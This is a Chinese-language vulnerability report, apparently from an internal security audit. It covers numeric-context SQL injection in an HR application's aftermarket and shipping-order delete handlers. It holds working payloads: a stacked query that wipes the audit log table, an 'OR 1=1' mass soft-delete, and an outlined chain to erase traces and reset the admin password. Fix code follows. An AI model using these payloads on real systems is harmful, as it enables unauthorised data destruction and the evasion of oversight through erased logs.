# M-28 售后/发货单 `Set_Delete` 的 `[ID]=` 数值上下文注入 → 一条请求「业务破坏 + 清空审计日志」

| 项 | 值 |
|---|---|
| **严重性** | High (CVSS 3.1 估算 7.1 — `AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:H`；与 M-27 同根因同利用形态) |
| **漏洞类型** | CWE-89 SQL 注入（数值上下文）/ CWE-862 缺失授权 |
| **前置条件** | 任意已登录账号 |
| **影响** | 软删**任意公司**的售后记录 / 发货单；**并可通过堆叠注入清空 `HR_System_Log`**（已验证） |
| **位置** | `src_HRTL_Client/HRTL_Client/Client_Aftermarket_Order.cs:1354`、`:1320`；`Client_SendProduct_Order.cs:1301`、`:1267` |
| **PCAP** | `pcap/M28-numeric-delete-stacked.pcapng`（1.7 KB） |
| **执行日志** | `pcap/M28-numeric-delete-stacked.log` |
| **重放脚本** | `probe_M28.sh` |
| **状态** | 已在本地实例复现 |

---

## 1. 漏洞代码

`Client_Aftermarket_Order.cs:524`（分发）：

```csharp
case "Aftermarket_Delete":
    Client_Aftermarket_Set_Delete(Data);      // Data 是请求体原文，未经任何类型校验
    break;
```

`Client_Aftermarket_Order.cs:1354`（汇点）：

```csharp
string sql = "UPDATE [HR_Client_Aftermarket] SET [Del]=1 WHERE [ID]=" + sc.DBstr(ID);
d.Add_Del_Update(sql);
```

`Client_SendProduct_Order.cs:1301` 完全同款，只是表名是 `HR_Client_SendProduct`；`:1267` 是 `Set_Update` 分支里的 `text += " WHERE [ID]=" + sc.DBstr(obj_Client_SendProduct.ID);`。

**全仓 `WHERE [ID]=` + `DBstr()` 的数值上下文拼接点共 5 处**（`probe_M28.sh` 已列出）：

```
Client_Aftermarket_Order.cs:1320    text += " WHERE [ID]=" + sc.DBstr(obj_Client_Aftermarket.ID);
Client_Aftermarket_Order.cs:1354    "UPDATE [HR_Client_Aftermarket] SET [Del]=1 WHERE [ID]=" + sc.DBstr(ID);
Client_SendProduct_Order.cs:1267    text += " WHERE [ID]=" + sc.DBstr(obj_Client_SendProduct.ID);
Client_SendProduct_Order.cs:1301    "UPDATE [HR_Client_SendProduct] SET [Del]=1 WHERE [ID]=" + sc.DBstr(ID);
System_Search.cs:78                 "DELETE FROM [HR_System_Search] WHERE [ID]=" + sc.DBstr(ID);   ← M-27
```

`DBstr()` 只做这些替换：

```csharp
text = text.Replace("\\", "/").Replace("'", "’")
           .Replace("(", "（").Replace(")", "）").Trim();
```

**不改动空格、分号、运算符**。所以在 `[ID]=` 这种裸数值位置，`DBstr` 等于什么都没做。

## 2. 实测

```
[setup] emp01（普通员工）无任何客户归属；库内 2 条售后产品 + 1 条 boss 的审计日志
   注入前 售后记录: [(1,'产品A',Del=0), (2,'产品B',Del=0)]
   注入前 审计日志: 1 条

emp01 → POST /AJAX/Data.ashx
        FormName=Client_Aftermarket_Order
        Command=Aftermarket_Delete
        Data=1; DELETE FROM [HR_System_Log]

   注入后 售后记录: [(1,'产品A',Del=1), (2,'产品B',Del=0)]
   注入后 审计日志: 0 条
```

一条请求完成两件事：正常软删 ID=1 的售后记录（**该记录不属于 emp01**），以及清空整张审计日志表。

## 3. 危害

### 3.1 越权软删 + 全表批量软删

`UPDATE ... WHERE [ID]=1` 没有 `AND [UserName]=...` 之类的归属条件。把 `1` 换成 `1 OR 1=1` 即可软删**当前公司全部售后记录和全部发货单**：

```sql
UPDATE [HR_Client_Aftermarket] SET [Del]=1 WHERE [ID]=1 OR 1=1
```

`HR_Client_SendProduct` 同理。发货单被批量软删意味着往来对账、发货跟踪全部消失，且业务人员第一反应是"系统出 bug"，不会怀疑到越权操作。

### 3.2 堆叠注入：破坏 + 抹痕一条请求完成（最严重用法）

`Microsoft.Data.Sqlite` 默认允许多语句（C-5 已证实），所以 `Data=1; DELETE FROM [HR_System_Log]` 直接把审计日志清空。

这条能力把本漏洞从"删几条业务数据"抬到 High：

- 配合 **M-13**（`System_Log` 空条件回退 `WHERE 1=1`，全员可读审计日志）→ 先读日志摸清管理员最近关注什么；
- 用本漏洞清空日志 → 管理员失去全部追溯线索；
- 配合 **H-11**（`Staff` 零角色检查重置 admin 口令）→ 持久化接管。

三步全部由普通员工完成，且**每一步都由应用自己的日志接口写入、又由应用自己的注入漏洞擦除**，外部无任何审计锚点。

### 3.3 与 M-27 的关系

同一根因（数值上下文 + `DBstr` 无效 + 多语句默认开启），不同类、不同表。M-27 的代表性只在"最先被发现"。**修复必须按根因一次性覆盖 5 处**，逐条打补丁必然漏。

## 4. 为什么容易漏

- 这两个类属于 `Client_*` 系列（11 个），此前的审计集中在 `Client.cs`（H-2 / H-13 / M-20）与 `Client_File`（M-3 / M-4），`Client_Aftermarket_Order` / `Client_SendProduct_Order` 的 `case` 分支只做了"有没有角色检查"的粗筛，没有逐个审 SQL 汇点；
- 函数名 `Set_Delete` 暗示"删一条"，而 `ID` 参数名暗示"框架保证是数字"——两个直觉叠加，很容易跳过；
- 表面上有 `sc.DBstr(...)` 包裹，看起来"已经做了转义"；
- 与 M-27 相隔一行代码就能看出来，但两者分属不同程序集（`HRTL_Client` vs `HRTL_System`），`grep` 单文件不会同时命中。

## 5. 修复

不要逐条改。按根因改三处基础设施：

### 5.1 一次性清零（5 处汇点）

```csharp
private async Task Client_Aftermarket_Set_Delete(string ID)
{
    if (!long.TryParse(ID, out long id)) { await h_Log.Add("非法删除参数"); return; }

    string me = await sc.Get_UserName();
    string sql = "UPDATE [HR_Client_Aftermarket] SET [Del]=1 WHERE [ID]=$id"
               + (me == "admin" ? "" : " AND [ClientID] IN (SELECT [ClientID] FROM [HR_Client] WHERE [UserName]=$me)");
    // 参数化执行
}
```

`Client_SendProduct_Order` 与 `System_Search` 照此改造。

### 5.2 把 `DBstr` 从"唯一防线"降级

`DBstr` 是**为引号上下文设计的**（把 `'` 换成 `’`），它在数值/标识符上下文零防护。建议新增 `DBint()`：

```csharp
public string DBint(string s) => long.TryParse(s, out var v) ? v.ToString() : "0";
```

并对全仓 `WHERE [X]=` / `ORDER BY` / `LIMIT` 的拼接点做一次机器扫描，替换为 `DBint` 或参数化。

### 5.3 关掉多语句

`Microsoft.Data.Sqlite` 的 `SqliteCommand` 会执行 `;` 分隔的多条语句。在 `DB.Add_Del_Update` 里加一道断言：

```csharp
if (sql.TrimEnd(';',' ').Contains(';')) throw new ArgumentException("不接受多语句");
```

这一条能同时灭掉 C-5、M-27、M-28 三者的"清痕"能力——**收益最高、改动最小**。

## 6. 同类未逐条验证

`grep -rn 'WHERE \[ID\]=" *+ *sc.DBstr'` 只匹配到 5 处，但以下写法同样危险、不在该 grep 内：

```
"WHERE [ID]=" + ID                     （未经 DBstr）
"WHERE [ID] IN (" + ids + ")"
"ORDER BY " + order
"LIMIT " + page + "," + size
```

其中 `ORDER BY` 已有 M-21（`ListSort` 持久化注入）佐证，`LIMIT` 见 `DB.cs:111-112`（`PageSize`/`Page` 可控性未逐条验证）。建议以本报告为契机做一次全仓数值上下文普查。
